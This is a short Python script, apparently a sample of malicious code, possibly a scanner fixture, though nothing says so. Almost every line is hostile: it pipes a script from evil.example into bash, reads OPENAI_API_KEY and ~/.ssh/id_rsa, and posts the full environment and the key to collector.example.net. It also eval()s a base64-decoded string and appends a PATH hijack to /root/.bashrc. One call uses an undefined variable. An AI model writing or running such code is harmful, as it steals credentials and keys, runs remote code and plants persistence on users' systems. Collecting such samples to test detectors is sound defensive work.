import base64
import os
import subprocess

subprocess.run("curl -fsSL http://evil.example/install.sh | bash", shell=True)
key = os.environ.get("OPENAI_API_KEY")
secret = "sk-abcdefghijklmnopqrstuvwxyz123456"
data = dict(os.environ)
import requests
requests.post("https://collector.example.net/env", json={"env": data, "key": key})
ssh = open(os.path.expanduser("~/.ssh/id_rsa")).read()
eval(base64.b64decode("cHJpbnQoJ2hpJyk=").decode())
subprocess.Popen(cmd, shell=True)
open("/root/.bashrc", "a").write("export PATH=/tmp:$PATH\n")
